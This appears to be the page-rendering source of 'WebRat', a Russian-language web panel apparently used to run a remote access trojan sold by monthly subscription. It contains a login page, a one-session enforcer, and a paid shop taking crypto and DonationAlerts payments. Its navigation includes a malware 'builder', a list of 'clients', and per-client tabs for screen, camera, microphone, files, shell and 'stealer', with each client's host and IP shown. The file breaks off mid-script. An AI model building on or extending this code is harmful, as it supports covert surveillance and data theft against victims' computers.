'use strict';

const DA_URL = String(process.env.DONATE_ALERTS_URL || 'https://www.donationalerts.com/r/dodo_paca').trim();

const PM_CRYPTO = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><ellipse cx="12" cy="6.6" rx="7" ry="3"/><path d="M5 6.6v5.2c0 1.66 3.13 3 7 3s7-1.34 7-3V6.6"/><path d="M5 11.8v5.2c0 1.66 3.13 3 7 3s7-1.34 7-3v-5.2"/></svg>';
const PM_CARD = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round"><rect x="2.6" y="5.4" width="18.8" height="13.2" rx="2.6"/><path d="M2.6 10.1h18.8"/><path d="M6.2 14.6h3.2"/></svg>';
const PM_DA = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="8.6"/><path d="M12 16.3s-3.5-2.05-3.5-4.15a1.95 1.95 0 0 1 3.5-1.2 1.95 1.95 0 0 1 3.5 1.2c0 2.1-3.5 4.15-3.5 4.15z"/></svg>';

const picker = (scope, cap) => {
  const def = cap.crypto ? 'crypto' : (cap.da ? 'da' : 'crypto');
  const cls = (m) => 'pm-i' + (m === def ? ' on' : '') + (m === 'card' ? ' off' : (m === 'da' && !cap.da ? ' off' : ''));
  return `<div class="pm" data-scope="${scope}" data-def="${def}">
<button type="button" class="${cls('crypto')}" data-m="crypto">${PM_CRYPTO}<span>крипта</span></button>
<button type="button" class="${cls('card')}" data-m="card">${PM_CARD}<span>карта · сбп</span><i>скоро</i></button>
<button type="button" class="${cls('da')}" data-m="da">${PM_DA}<span>donation alerts</span>${cap.da ? '' : '<i>off</i>'}</button>
</div>`;
};

const esc = (s) => String(s).replace(/[&<>"']/g, (c) => ({
  '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'
}[c]));

const MON = ['янв', 'фев', 'мар', 'апр', 'мая', 'июн', 'июл', 'авг', 'сен', 'окт', 'ноя', 'дек'];

function fmtLeft(until) {
  const ms = Math.max(0, Number(until || 0) - Date.now());
  const d = Math.floor(ms / 864e5);
  const h = Math.floor((ms % 864e5) / 36e5);
  const m = Math.floor((ms % 36e5) / 6e4);
  const s = Math.floor((ms % 6e4) / 1000);
  if (!ms) return '0ч.';
  if (d) return `${d}д. ${h}ч.`;
  if (h) return `${h}ч. ${m}м.`;
  if (m) return `${m}м. ${s}с.`;
  return `${s}с.`;
}

function fmtDate(ms) {
  const d = new Date(ms);
  return `${d.getDate()} ${MON[d.getMonth()]} ${d.getFullYear()}, ` +
    `${String(d.getHours()).padStart(2, '0')}:${String(d.getMinutes()).padStart(2, '0')}`;
}

const LEFT_TICK = `<script>
function leftTick(){for(const el of document.querySelectorAll('.left')){const ms=Math.max(0,Number(el.dataset.until)-Date.now());const d=Math.floor(ms/864e5),h=Math.floor(ms%864e5/36e5),m=Math.floor(ms%36e5/6e4),s=Math.floor(ms%6e4/1000);el.textContent=ms<=0?'0ч.':d?d+'д. '+h+'ч.':h?h+'ч. '+m+'м.':m?m+'м. '+s+'с.':s+'с.';}}
setInterval(leftTick,1000);
</script>`;

const SESSION = `<script>
(function(){
  var KEY = 'webrat.sid';
  var sid = '';
  try {
    sid = localStorage.getItem(KEY) || '';
    if (!sid) {
      sid = Math.random().toString(36).slice(2) + Date.now().toString(36) + Math.random().toString(36).slice(2);
      localStorage.setItem(KEY, sid);
    }
  } catch {}
  if (!sid) return;

  var of = window.fetch;
  window.fetch = function (u, o) {
    o = o || {};
    var h = new Headers(o.headers || {});
    h.set('x-webrat-sid', sid);
    o.headers = h;
    return of.call(this, u, o);
  };

  var blocked = false;

  function hide() {
    var d = document.getElementById('sess');
    if (d) d.remove();
  }

  function take() {
    of.call(window, '/api/session/force', { method: 'POST', headers: { 'x-webrat-sid': sid } })
      .catch(function () {})
      .then(function () { hide(); location.reload(); });
  }

  function overlay() {
    if (document.getElementById('sess')) return;
    var d = document.createElement('div');
    d.id = 'sess';
    d.className = 'sess';
    d.innerHTML = '<div class="card"><div class="auth-logo">сессия занята</div>' +
      '<div class="auth-sub">аккаунт открыт на другом устройстве</div>' +
      '<p class="out" style="margin:14px 0">Один аккаунт — одна сессия. Если забрать её себе, вторая сторона вылетит.</p>' +
      '<button class="btn pri wide" id="sess-take">забрать сессию</button>' +
      '<button class="btn wide" id="sess-out" style="margin-top:8px">выйти из аккаунта</button></div>';
    document.body.appendChild(d);
    d.querySelector('#sess-take').onclick = take;
    d.querySelector('#sess-out').onclick = function () {
      of.call(window, '/api/logout', { method: 'POST' }).then(function () { location.href = '/'; });
    };
  }

  function beat() {
    of.call(window, '/api/session/claim', { method: 'POST', headers: { 'x-webrat-sid': sid } })
      .then(function (r) { return r.ok ? r.json().catch(function () { return null; }) : null; })
      .then(function (j) {
        if (!j) return;
        if (j.busy) { blocked = true; overlay(); }
        else if (blocked) { blocked = false; hide(); location.reload(); }
      })
      .catch(function () {});
  }

  function start() {
    beat();
    setInterval(beat, 12000);
    document.addEventListener('visibilitychange', function () { if (!document.hidden) beat(); });
  }

  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', start);
  else start();
})();
</script>`;

const ABOUT_GIF = '/Q3YHUd9e0CP7qXFh8.gif';

const extra = `
.pay-alert{margin:14px 0 2px;border:1px solid #7a3b12;background:#1a0f07;border-radius:8px;padding:11px 10px;animation:pay-flash 1.1s ease 2}
.pay-alert[hidden]{display:none}
.pay-alert.bad{border-color:#7a1b1b;background:#1a0a0a;animation:pay-flash-bad .9s ease 2}
.pay-alert-t{font:600 12.5px/1.5 Rubik,sans-serif;color:#ffb37a;letter-spacing:.01em}
.pay-alert-t b{color:#fff;font:700 15px ui-monospace,monospace}
.pay-alert.bad .pay-alert-t{color:#ff8a80}
.pay-alert.bad .pay-alert-t b{color:#ff8a80}
@keyframes pay-flash{0%,100%{box-shadow:0 0 0 0 rgba(255,140,60,0)}50%{box-shadow:0 0 0 3px rgba(255,140,60,.28)}}
@keyframes pay-flash-bad{0%,100%{box-shadow:0 0 0 0 rgba(255,80,80,0)}50%{box-shadow:0 0 0 3px rgba(255,80,80,.3)}}
.pay-code{margin-top:10px}
.pay-code[hidden]{display:none}
.pay-code-t{font:500 9px ui-monospace,monospace;letter-spacing:.1em;text-transform:uppercase;color:#8a6a4a;margin-bottom:6px}
.da-code{display:block;width:100%;font:700 22px ui-monospace,monospace;letter-spacing:.18em;color:#fff;background:#0d0d0d;border:1px dashed #6b4a2a;padding:12px 8px;cursor:pointer;user-select:all;text-align:center;border-radius:8px;word-break:break-all}
.da-code:hover{border-color:var(--acc);color:var(--acc)}
.pay-card.bad{border-color:#5a2020}
.row:hover{background:#141414}
.ua form{display:flex;gap:6px;align-items:center;margin:2px 0}
.ua input{width:130px}
td a{color:#e8e8e8;text-decoration:none}
.sh{background:#0b0b0b;border:1px solid #1e1e1e;border-radius:8px;padding:10px;font:13px/1.5 Rubik,sans-serif;color:#bbb;min-height:180px;white-space:pre-wrap;word-break:break-all;max-height:52vh;overflow:auto}
.sh-in{display:flex;gap:8px;margin-top:8px}
.sh-in input{flex:1}
.shot{width:100%;height:auto;object-fit:contain;display:block;cursor:default}
.rd{height:auto;min-height:200px;align-content:center}
#stage:fullscreen{background:#000;display:flex;align-items:center;justify-content:center}
#stage:fullscreen .shot{max-height:100vh;width:auto}
.pr-bar{display:flex;gap:8px;margin-bottom:10px;align-items:center}
.pr-bar .search{flex:1}
.pr-list{border:1px solid #1e1e1e;border-radius:8px;overflow:auto;max-height:62vh}
.pr-row{display:flex;gap:9px;align-items:center;padding:5px 8px;font:12px/1.5 ui-monospace,monospace;color:#bbb;border-bottom:1px solid #121212;cursor:default;white-space:nowrap}
.pr-row:hover{background:#141414}
.pr-row.sel{background:#191919}
.pr-ico{width:15px;height:15px;flex:none;object-fit:contain}
.pr-pid{color:#6f6f6f;min-width:54px;text-align:right}
.pr-name{color:#e8e8e8;min-width:160px}
.pr-path{color:#6f6f6f;overflow:hidden;text-overflow:ellipsis}
.pr-row.own .pr-name{color:var(--acc)}
.sw{display:flex;align-items:center;gap:9px;margin:7px 0;cursor:pointer;user-select:none;font-size:13px;color:#bbb}
.sw input{position:absolute;opacity:0;pointer-events:none}
.sw-i{position:relative;width:34px;height:18px;border-radius:9px;background:#1b1b1b;border:1px solid #272727;transition:.15s;flex:none}
.sw-i::after{content:"";position:absolute;top:2px;left:2px;width:12px;height:12px;border-radius:50%;background:#777;transition:.15s}
.sw input:checked+.sw-i{background:#1f1f1f;border-color:var(--acc)}
.sw input:checked+.sw-i::after{left:17px;background:var(--acc)}
.sw.off,.fld.off,#hook-tg.off,#keys.off{opacity:.4;pointer-events:none}
.tab-pane[hidden]{display:none}
.filters{display:flex;gap:6px;align-items:center;margin-bottom:10px;flex-wrap:wrap}
.seg{background:#0d0d0d;border:1px solid var(--line2);color:var(--dim);padding:6px 11px;font:500 9px Rubik,sans-serif;letter-spacing:.1em;text-transform:uppercase;cursor:pointer}
.seg:hover{color:#fff}
.seg.active{background:var(--fg);border-color:var(--fg);color:#000}
.filters select{margin-left:auto}
tbody tr.row{cursor:pointer}
.flag{width:18px;height:12px;display:block;object-fit:cover}
.mini-shot{width:34px;height:20px;display:block;object-fit:cover;border:1px solid #1c1c1c;background:#0a0a0a}
.mini-ph{display:block;width:34px;height:20px;border:1px solid #1c1c1c;background:#0c0c0c}
.about p{font:400 12.5px/1.9 Rubik,sans-serif;color:#a8a8a8;max-width:62ch;margin-bottom:12px}
.about h3{margin-top:18px}
.about ul{margin:0 0 14px 16px;font:400 12.5px/1.9 Rubik,sans-serif;color:#a8a8a8}
.about b{color:#e8e8e8;font-weight:500}
.about .sign{margin-top:20px;font:500 10px Rubik,sans-serif;letter-spacing:.14em;text-transform:uppercase;color:#4a4a4a}
.about-gif{margin:-20px -20px 18px;border-bottom:1px solid var(--line);background:#050505;overflow:hidden;line-height:0}
.about-gif img{width:100%;display:block}
.fun-grid{display:grid;gap:8px;grid-template-columns:repeat(auto-fill,minmax(225px,1fr));align-items:start}
.fun-grid .card{padding:10px}
.fun-grid h3{margin:0 0 6px;font-size:11px}
.fun-grid .fld{margin-bottom:5px}
.fun-grid .btn.wide{margin-top:5px}
.fun-grid .out{margin-top:6px;font-size:11px}
.fun-2{display:flex;gap:6px}
.fun-2>*{flex:1;min-width:0}
.fun-grid textarea{width:100%;background:#0b0b0b;border:1px solid var(--line2);color:var(--fg);padding:6px;font:12px Rubik,sans-serif;resize:vertical;outline:none;border-radius:0}
.lg-time{color:#6f6f6f;white-space:nowrap;font:11px ui-monospace,monospace}
.lg-kind{border:1px solid;padding:1px 6px;font:500 9px Rubik,sans-serif;letter-spacing:.08em;text-transform:uppercase;white-space:nowrap}
.lg-d{color:#9a9a9a;font-size:12px}
.tk-bar{display:flex;gap:8px;align-items:center;flex-wrap:wrap;background:#0b0b0b;border:1px solid #1e1e1e;border-radius:8px;padding:8px 10px;margin-bottom:10px}
.tk-bar .btn{white-space:nowrap}
.tk-bar [hidden]{display:none}
.tk-bar .btn[disabled]{opacity:.35;pointer-events:none}
.tk-sp{flex:1}
.tk-prog{height:3px;border-radius:2px;background:#161616;overflow:hidden;margin-bottom:12px;display:none}
.tk-prog.on{display:block}
.tk-prog i{display:block;height:100%;width:0;background:var(--acc);transition:width .3s linear}
.sk-log{font:12px/1.75 ui-monospace,monospace;color:#8a8a8a;background:#0b0b0b;border:1px solid #1e1e1e;border-radius:8px;padding:10px;min-height:170px;max-height:46vh;overflow:auto;white-space:pre-wrap;word-break:break-all}
.sk-log .ok{color:#4ade80}
.sk-log .er{color:#ef4444}
.sk-log .dm{color:#5c5c5c}
.beta{display:inline-block;font:500 8px Rubik,sans-serif;letter-spacing:.12em;text-transform:uppercase;background:var(--acc);color:#000;padding:2px 5px;border-radius:3px;vertical-align:middle;margin-left:6px}
.warn{background:#12100a;border:1px solid #3a2f12;border-radius:8px;padding:10px 12px;margin-bottom:12px;font:12.5px/1.7 Rubik,sans-serif;color:#d8b45a}
.sess{position:fixed;inset:0;background:rgba(6,6,6,.95);display:flex;align-items:center;justify-content:center;padding:20px;z-index:9999}
.sess .card{max-width:400px;text-align:center}
.join-bar{display:flex;gap:8px;align-items:center;flex-wrap:wrap}
.join-bar .btn{flex:1;min-width:120px}
.jn{cursor:pointer}
.st-tiles{display:grid;gap:8px;grid-template-columns:repeat(auto-fill,minmax(150px,1fr));margin-bottom:14px}
.st-tile{background:#0b0b0b;border:1px solid #1e1e1e;border-radius:8px;padding:9px 11px}
.st-tile span{display:block;font:500 9px Rubik,sans-serif;letter-spacing:.11em;text-transform:uppercase;color:#5f5f5f}
.st-tile b{display:block;margin-top:4px;font:500 15px ui-monospace,monospace;color:#e8e8e8}
.st-grid{display:grid;gap:10px;grid-template-columns:repeat(auto-fill,minmax(330px,1fr))}
.st-card{background:#0b0b0b;border:1px solid #1e1e1e;border-radius:8px;padding:9px 11px}
.st-head{display:flex;justify-content:space-between;align-items:baseline;margin-bottom:6px}
.st-head span{font:500 9px Rubik,sans-serif;letter-spacing:.11em;text-transform:uppercase;color:#5f5f5f}
.st-head b{font:500 12px ui-monospace,monospace;color:#e8e8e8}
.st-chart{display:block;width:100%;height:74px}
.st-chart svg{display:block}
.pay{position:fixed;inset:0;background:rgba(5,5,5,.92);display:flex;align-items:center;justify-content:center;padding:20px;z-index:9998}
.pay[hidden]{display:none}
.pay [hidden]{display:none!important}
.pay-card{position:relative;width:100%;max-width:360px;background:#0b0b0b;border:1px solid #232323;border-radius:14px;padding:22px 20px;text-align:center}
.pay-card.done{border-color:#2a4a33;animation:pay-pop .45s ease}
@keyframes pay-pop{0%{transform:scale(.94)}60%{transform:scale(1.03)}100%{transform:scale(1)}}
.pay-x{position:absolute;top:7px;right:9px;background:none;border:0;color:#6f6f6f;font:400 19px/1 Rubik,sans-serif;cursor:pointer}
.pay-x:hover{color:#fff}
.pay-ring{width:56px;height:56px;margin:4px auto 16px;border-radius:50%;border:2px solid #222;border-top-color:var(--acc);animation:pay-spin .9s linear infinite}
@keyframes pay-spin{to{transform:rotate(360deg)}}
.pay-ok{width:70px;height:70px;margin:2px auto 14px;display:block}
.pay-ok circle{fill:none;stroke:#4ade80;stroke-width:3;stroke-dasharray:164;stroke-dashoffset:164;animation:pay-draw .55s ease forwards}
.pay-ok path{fill:none;stroke:#4ade80;stroke-width:4;stroke-linecap:round;stroke-linejoin:round;stroke-dasharray:48;stroke-dashoffset:48;animation:pay-draw .35s .5s ease forwards}
@keyframes pay-draw{to{stroke-dashoffset:0}}
.pay-t{font:600 13px Rubik,sans-serif;letter-spacing:.02em;color:#eee}
.pay-s{font:12px/1.6 Rubik,sans-serif;color:#8a8a8a;margin-top:6px}
.pay-s b{color:#e8e8e8}
.pay-qr{width:170px;height:170px;margin:14px auto 10px;background:#fff;border-radius:10px;padding:8px;box-sizing:content-box}
.pay-qr svg{display:block;width:100%;height:100%}
.pay-qr-load{display:flex;align-items:center;justify-content:center;height:100%;color:#999;font:12px Rubik,sans-serif}
.pay-bar{height:3px;background:#191919;border-radius:2px;overflow:hidden;margin:12px 0 8px}
.pay-bar i{display:block;height:100%;width:100%;background:var(--acc);transition:width 1s linear}
.pay-tm{font:11px ui-monospace,monospace;color:#5f5f5f;min-height:14px}
.pay-act{display:flex;gap:6px;margin-top:9px}
.pay-act .btn{flex:1;font-size:10px;padding:8px 4px}
.pay-hint{margin-top:12px;border:1px solid #3a2f12;background:#12100a;border-radius:8px;padding:10px;font:12px/1.6 Rubik,sans-serif;color:#d8b45a;text-align:left}
.pay-hint b{color:#f0cf7a}
.pay-hint a{color:#f0cf7a}
.pay-in{display:flex;gap:6px;align-items:center;margin-top:10px}
.pay-in input{flex:1;min-width:0;background:#0b0b0b;border:1px solid var(--line2);color:var(--fg);padding:8px 10px;font:13px ui-monospace,monospace;outline:none;border-radius:0}
.pay-in span{font:500 10px Rubik,sans-serif;letter-spacing:.1em;text-transform:uppercase;color:#6f6f6f}
.pay-in .btn{white-space:nowrap}
.pm{display:flex;gap:6px;margin-top:10px}
.pm-i{position:relative;flex:1;min-width:0;display:flex;flex-direction:column;align-items:center;gap:5px;background:#0b0b0b;border:1px solid var(--line2);color:var(--dim);padding:8px 3px;cursor:pointer;font:500 8px Rubik,sans-serif;letter-spacing:.05em;text-transform:uppercase;transition:.12s}
.pm-i svg{width:17px;height:17px;display:block;flex:none}
.pm-i span{max-width:100%;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.pm-i i{position:absolute;top:-6px;right:-2px;font:600 7px Rubik,sans-serif;font-style:normal;letter-spacing:.06em;text-transform:uppercase;background:#1a1a1a;border:1px solid var(--line2);color:var(--dim2);padding:1px 3px}
.pm-i:hover{color:#fff;border-color:#3a3a3a}
.pm-i.on{color:#000;background:var(--acc);border-color:var(--acc)}
.pm-i.on i{background:#000;color:var(--acc);border-color:#000}
.pm-i.off svg{opacity:.55}
.pm-note{margin-top:8px;font:11px/1.65 Rubik,sans-serif;color:#8a8a8a;border-left:2px solid #2c3a20;padding-left:8px}
.pm-note[hidden]{display:none}
.pm-note b{color:#e8e8e8}
.pm-note a{color:var(--acc);border-bottom:1px solid #2c3a20}
.pm-note.warn{border-left-color:#d8b45a;animation:pm-shake .4s ease}
@keyframes pm-shake{0%,100%{transform:translateX(0)}30%{transform:translateX(-3px)}70%{transform:translateX(3px)}}
@media(max-width:400px){.pm-i span{font-size:7px}}
`;

const SNOW = `<script>
(function(){
  var cv, g, fl, W, H, raf;
  function mk() {
    return {
      x: Math.random() * W, y: Math.random() * H,
      r: 3 + Math.random() * 7,
      s: 0.25 + Math.random() * 0.75,
      a: Math.random() * Math.PI,
      o: 0.25 + Math.random() * 0.5,
      w: 0.5 + Math.random() * 0.5
    };
  }
  function flake(f) {
    g.save();
    g.translate(f.x, f.y);
    g.rotate(f.a);
    g.strokeStyle = 'rgba(255,255,255,' + f.o + ')';
    g.lineWidth = f.w;
    g.beginPath();
    for (var i = 0; i < 6; i++) {
      var ang = i * Math.PI / 3;
      var dx = Math.cos(ang), dy = Math.sin(ang);
      g.moveTo(0, 0);
      g.lineTo(dx * f.r, dy * f.r);
      var bx = dx * f.r * 0.62, by = dy * f.r * 0.62;
      for (var s = -1; s <= 1; s += 2) {
        var ba = ang + s * 0.72;
        g.moveTo(bx, by);
        g.lineTo(bx + Math.cos(ba) * f.r * 0.34, by + Math.sin(ba) * f.r * 0.34);
      }
    }
    g.stroke();
    g.restore();
  }
  function tick() {
    g.clearRect(0, 0, W, H);
    for (var i = 0; i < fl.length; i++) {
      var f = fl[i];
      f.a += 0.004;
      f.y += f.s;
      f.x += Math.sin(f.y / 60) * 0.5;
      if (f.y > H + 12) { f.y = -12; f.x = Math.random() * W; }
      if (f.x > W + 12) f.x = -12;
      if (f.x < -12) f.x = W + 12;
      flake(f);
    }
    raf = requestAnimationFrame(tick);
  }
  function start() {
    if (window.matchMedia('(prefers-reduced-motion: reduce)').matches) return;
    cv = document.createElement('canvas');
    cv.id = 'snow';
    document.body.appendChild(cv);
    g = cv.getContext('2d');
    W = cv.width = window.innerWidth;
    H = cv.height = window.innerHeight;
    fl = [];
    var n = Math.min(70, Math.round(W / 22));
    for (var i = 0; i < n; i++) fl.push(mk());
    window.addEventListener('resize', function () {
      W = cv.width = window.innerWidth;
      H = cv.height = window.innerHeight;
    });
    tick();
  }
  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', start);
  else start();
})();
</script>`;

const head = (title, accent, snow) => `<!doctype html><html lang="ru"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="color-scheme" content="dark"><title>WebRat · ${esc(title)}</title>
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Rubik:wght@400;500;600;700&display=swap" rel="stylesheet">
<link rel="stylesheet" href="/style.css">
<style>:root{--acc:${/^#[0-9a-f]{6}$/i.test(accent || '') ? accent : '#8a8a8a'}}${extra}</style>${SESSION}</head>`;

function authPage(error) {
  return head('вход', '#8a8a8a', true) + `<body><div class="auth">
<form class="card" method="post" action="/api/login">
  <div class="auth-logo">WebRat <span class="beta">beta</span></div>
  <div class="auth-sub">вход в панель</div>
  ${error ? `<div class="err">${esc(error)}</div>` : ''}
  <label class="fld"><span>логин</span><input name="login" required minlength="3" maxlength="32" autocomplete="username" autofocus></label>
  <label class="fld"><span>пароль</span><input name="password" type="password" required minlength="4" autocomplete="current-password"></label>
  <button class="btn pri wide">войти</button>
  <div class="alt">регистрации нет — аккаунты выдаёт админ</div>
  <div class="alt">один аккаунт — одна сессия, на двоих не расшарить</div>
</form></div>${SNOW}</body></html>`;
}

function sidebar(user, active) {
  const item = (key, label, href) =>
    `<a class="nav-item${active === key ? ' active' : ''}" href="${href}">${label}</a>`;
  return `<aside><div class="logo">WebRat <span class="beta">beta</span><span>panel v1.4</span></div><nav>
${item('shop', 'магазин', '/app/shop')}
${item('about', 'о проекте', '/app/about')}
${item('clients', 'клиенты', '/app')}
${item('status', 'статус', '/app/status')}
${item('logs', 'логи', '/app/logs')}
${item('builder', 'builder', '/app/builder')}
${item('settings', 'настройки', '/app/settings')}
${user.role === 'admin' ? item('users', 'пользователи', '/app/users') : ''}
</nav><div class="side-foot">${esc(user.login)}<br>${user.premium ? `подписка: ${esc(user.plan || 'да')}${user.premiumUntil ? ' · ' + fmtLeft(user.premiumUntil) : ''}` : 'подписки нет'}</div></aside>`;
}

function clientSidebar(user, c, tab) {
  const item = (key, label, href) =>
    `<a class="nav-item${tab === key ? ' active' : ''}" href="${href}">${label}</a>`;
  const href = `/app/client/${encodeURIComponent(c.id)}`;
  return `<aside><div class="logo">${esc(c.host)}<span>${c.status === 'on' ? 'online' : 'offline'}</span></div><nav>
<a class="nav-item back" href="/app"><span class="arrow">←</span>back</a>
${item('rd', 'экран', href)}
${item('cam', 'камера', href + '?tab=cam')}
${item('mic', 'микрофон', href + '?tab=mic')}
${item('fm', 'файлы', href + '?tab=fm')}
${item('proc', 'процессы', href + '?tab=proc')}
${item('sh', 'shell', href + '?tab=sh')}
${item('steal', 'stealer <span class="beta">beta</span>', href + '?tab=steal')}
${item('fun', 'fun', href + '?tab=fun')}
</nav><div class="side-foot">${esc(user.login)}<br>${esc(c.ip)}</div></aside>`;
}

function paywall() {
  return `<div class="gate"><div class="card">
<div class="auth-logo">подписка</div>
<div class="auth-sub">доступ по подписке</div>
<p class="gate-text">Оформи подписку на месяц — доступ откроется сразу после оплаты.</p>
<a class="btn pri wide" href="/app/shop">открыть магазин</a>
<form method="post" action="/api/activate" style="margin-top:12px">
<label class="fld"><span>ключ активации</span><input name="key" placeholder="xxxx" autocomplete="off"></label>
<button class="btn wide">активировать ключом</button>
</form>
</div></div>`;
}

function shopPage(user, plans, err = '', cap = {}, donated = 0, donatedRub = 0) {
  const until = Number(user.premiumUntil) || 0;
  const canPay = !!(cap.crypto || cap.da);

  const card = (p, hot) => {
    const scope = 'sub:' + p.key;
    return `<div class="card" style="max-width:420px">
<h3>${esc(p.title)}${hot ? ' · выгоднее' : ''}</h3>
<div class="out">${p.days} дней доступа · <b>${p.price} ₽</b></div>
${picker(scope, cap)}
<div class="pm-note" data-note="card" hidden>карта и сбп ещё не подключены — оплати <b>криптой</b> или через <a href="${DA_URL}" target="_blank" rel="noopener">donation alerts</a></div>
<div class="pm-note" data-note="da" hidden>переведи <b>${p.price} ₽</b> + копейки на donation alerts — точную сумму покажем в окне оплаты, она уникальна и сама закроет заказ. код в сообщение по желанию. <a href="${DA_URL}" target="_blank" rel="noopener">открыть</a></div>
<button class="btn pri wide pay-go" data-plan="${esc(p.key)}" data-scope="${scope}" style="margin-top:10px"${canPay ? '' : ' disabled'}>оплатить</button></div>`;
  };

  const body = plans.map((p, i) => card(p, i === plans.length - 1)).join('');

  const don = `<div class="card" style="max-width:420px">
<h3>донат</h3>
<div class="out">поддержать проект${donated > 0 ? ` · уже отправлено <b>${donated} USDT</b>` : ''}${donatedRub > 0 ? ` · через da <b>${donatedRub} ₽</b>` : ''}</div>
${picker('donate', cap)}
<div class="pm-note" data-note="card" hidden>карта и сбп ещё не подключены — донат <b>криптой</b> или через <a href="${DA_URL}" target="_blank" rel="noopener">donation alerts</a></div>
<div class="pm-note" data-note="da" hidden>минимум 50 ₽, сумму вводишь здесь — код для поля «сообщение» покажем в окне оплаты. <a href="${DA_URL}" target="_blank" rel="noopener">открыть donation alerts</a></div>
<div class="pay-in">
<input id="dn-amt" type="text" inputmode="decimal" placeholder="5" autocomplete="off" spellcheck="false"${canPay ? '' : ' disabled'}>
<span id="dn-unit">usdt</span>
<button class="btn pri" id="dn-go"${canPay ? '' : ' disabled'}>задонатить</button>
</div>
<div class="out" style="margin-top:8px">подписку не продлевает, просто спасибо</div>
</div>`;

  return head('магазин', user.accent, user.snow !== false) + `<body><div class="app">${sidebar(user, 'shop')}<main>
<header class="top"><span class="pill">магазин</span><span class="pill">${cap.crypto ? 'crypto pay' : 'crypto off'}</span><span class="pill">${cap.da ? 'donation alerts' : 'da off'}</span></header>
<div class="content">
<div class="bar"><h2>подписка на месяц</h2></div>
${err ? `<div class="err" style="margin-bottom:12px">${esc(err)}</div>` : ''}
<div class="card" style="max-width:420px;margin-bottom:16px">
<div class="out">статус: <b>${user.premium ? 'активна' : 'нет'}</b>${user.premium ? ` · ${esc(user.plan || '—')} · осталось <b class="left" data-until="${until}">${fmtLeft(until)}</b>` : ''}</div>
<div class="out" style="margin-top:8px">крипта — счёт в telegram по qr, подписка включается сама. donation alerts — перевод по ссылке, сервер ловит его по коду из сообщения и по сумме с копейками</div>
</div>
${body}
${don}
<div class="out" style="margin-top:14px">оплатил, а доступа нет? <a href="/app/settings?tab=sub">страница подписки</a> → «проверить оплату»</div>
<div class="out" style="margin-top:8px">или поддержать напрямую: <a href="${DA_URL}" target="_blank" rel="noopener">donation alerts</a></div>
</div></main></div>${user.snow !== false ? SNOW : ''}
<div class="pay" id="pay" hidden>
<div class="pay-card" id="pay-card">
<button class="pay-x" id="pay-x" title="закрыть">×</button>
<div class="pay-ring" id="pay-ring"></div>
<svg class="pay-ok" id="pay-ok" viewBox="0 0 64 64" hidden><circle cx="32" cy="32" r="26"/><path d="M20 33.5 L28.5 42 L44 24"/></svg>
<div class="pay-t" id="pay-t">ожидание оплаты</div>
<div class="pay-s" id="pay-s">создаём счёт…</div>
<div class="pay-alert" id="pay-alert" hidden>
<div class="pay-alert-t">переведи ровно <b id="pay-alert-sum">—</b>, копейки важны</div>
<div class="pay-code" id="pay-code" hidden>
<div class="pay-code-t">код в поле «сообщение» — по желанию</div>
<button type="button" class="da-code" id="pay-code-v" title="скопировать код">—</button>
</div>
</div>
<div class="pay-qr" id="pay-qr" hidden></div>
<div class="pay-bar" id="pay-bar"><i></i></div>
<div class="pay-tm" id="pay-tm"></div>
<div class="pay-act" id="pay-act">
<button class="btn pri" id="pay-open">открыть</button>
<button class="btn" id="pay-copy">копировать ссылку</button>
</div>
<div class="pay-act" id="pay-act2">
<button class="btn" id="pay-check">проверить оплату</button>
</div>
<div class="pay-hint" id="pay-hint" hidden>
<div id="pay-hint-t"></div>
<button class="btn pri wide" id="pay-retry" style="margin-top:8px">оплатить заново</button>
</div>
</div>
</div>
<script>
(function(){
  var DA = '${DA_URL}';
  var pay = document.getElementById('pay');
  var card = document.getElementById('pay-card');
  var ring = document.getElementById('pay-ring');
  var ok = document.getElementById('pay-ok');
  var t = document.getElementById('pay-t');
  var s = document.getElementById('pay-s');
  var alertBox = document.getElementById('pay-alert');
  var alertSum = document.getElementById('pay-alert-sum');
  var codeBox = document.getElementById('pay-code');
  var codeVal = document.getElementById('pay-code-v');
  var qr = document.getElementById('pay-qr');
  var bar = document.getElementById('pay-bar').firstElementChild;
  var tm = document.getElementById('pay-tm');
  var hint = document.getElementById('pay-hint');
  var hintT = document.getElementById('pay-hint-t');
  var act = document.getElementById('pay-act');
  var act2 = document.getElementById('pay-act2');
  var btnOpen = document.getElementById('pay-open');
  var btnCopy = document.getElementById('pay-copy');
  var btnCheck = document.getElementById('pay-check');
  var btnRetry = document.getElementById('pay-retry');
  var btnX = document.getElementById('pay-x');
  var dnAmt = document.getElementById('dn-amt');
  var dnGo = document.getElementById('dn-go');
  var dnUnit = document.getElementById('dn-unit');

  var cur = null, left = 0, tot = 0, tickT = null, watchT = null, pollT = null, seen = false;
  var methods = {};

  function stop(){
    clearInterval(tickT); clearTimeout(watchT); clearTimeout(pollT);
    tickT = watchT = pollT = null;
  }

  function host(scope){
    var box = document.querySelector('.pm[data-scope="' + scope + '"]');
    return box ? box.closest('.card') : null;
  }

  function warn(scope){
    var h = host(scope);
    if (!h) return;
    var n = h.querySelector('.pm-note[data-note="card"]');
    if (!n) return;
    n.hidden = false;
    n.classList.remove('warn');
    void n.offsetWidth;
    n.classList.add('warn');
  }

  function paintUnit(){
    if (!dnUnit) return;
    var m = methods.donate || 'crypto';
    dnUnit.textContent = m === 'crypto' ? 'usdt' : '₽';
    if (dnAmt) dnAmt.placeholder = m === 'crypto' ? '5' : '100';
  }

  function pmInit(scope){
    var box = document.querySelector('.pm[data-scope="' + scope + '"]');
    if (!box) return;
    methods[scope] = box.dataset.def || 'crypto';
    var h = host(scope);
    var btns = box.querySelectorAll('.pm-i');
    var notes = h ? h.querySelectorAll('.pm-note') : [];
    function paint(){
      for (var i = 0; i < btns.length; i++) btns[i].classList.toggle('on', btns[i].dataset.m === methods[scope]);
      for (var k = 0; k < notes.length; k++) notes[k].hidden = notes[k].dataset.note !== methods[scope];
      if (scope === 'donate') paintUnit();
    }
